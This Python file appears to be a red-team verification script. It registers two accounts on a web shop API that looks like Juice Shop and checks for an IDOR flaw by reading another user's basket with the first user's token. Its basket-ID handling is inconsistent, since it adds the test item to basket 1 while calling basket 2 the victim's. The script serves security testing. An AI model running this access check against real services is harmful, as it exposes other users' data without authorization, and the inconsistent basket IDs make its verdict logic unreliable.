import secrets

from redteam.transport.client import TransportClient


def _register_and_login(client: TransportClient, base_url: str, email: str, password: str) -> dict:
    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    data = login.json()["authentication"]
    return {"token": data["token"], "user_id": data["userId"] if "userId" in data else None}


def verify_idor_basket(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms IDOR only when accessing another user's basket with our own
    token returns a genuinely different (their) basket, not a 401/403 and
    not the same empty shape we'd get anyway.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)

    user_a = _register_and_login(client, base_url, f"idor_a_{suffix}@example.com", "Password123!")
    user_b = _register_and_login(client, base_url, f"idor_b_{suffix}@example.com", "Password123!")

    # Put a distinctive item in user B's basket so we can tell if we really see it
    client.request(
        "POST", f"{base_url}/api/BasketItems/",
        json={"BasketId": 1, "ProductId": 1, "quantity": 1},
        headers={"Authorization": f"Bearer {user_b['token']}"},
    )

    # Authorized baseline: user A reads their OWN basket (id 1, say) — may be empty/theirs
    own_resp = client.request(
        "GET", f"{base_url}/rest/basket/1",
        headers={"Authorization": f"Bearer {user_a['token']}"},
    )

    # The attack: user A's token, but asking for basket id belonging to user B
    manipulated_resp = client.request(
        "GET", f"{base_url}/rest/basket/2",
        headers={"Authorization": f"Bearer {user_a['token']}"},
    )

    confirmed = (
        manipulated_resp.status_code == 200
        and manipulated_resp.text != own_resp.text
        and '"Products"' in manipulated_resp.text
    )

    client.close()
    return {
        "confirmed": confirmed,
        "own_status": own_resp.status_code,
        "manipulated_status": manipulated_resp.status_code,
        "own_body": own_resp.text[:200],
        "manipulated_body": manipulated_resp.text[:200],
    }
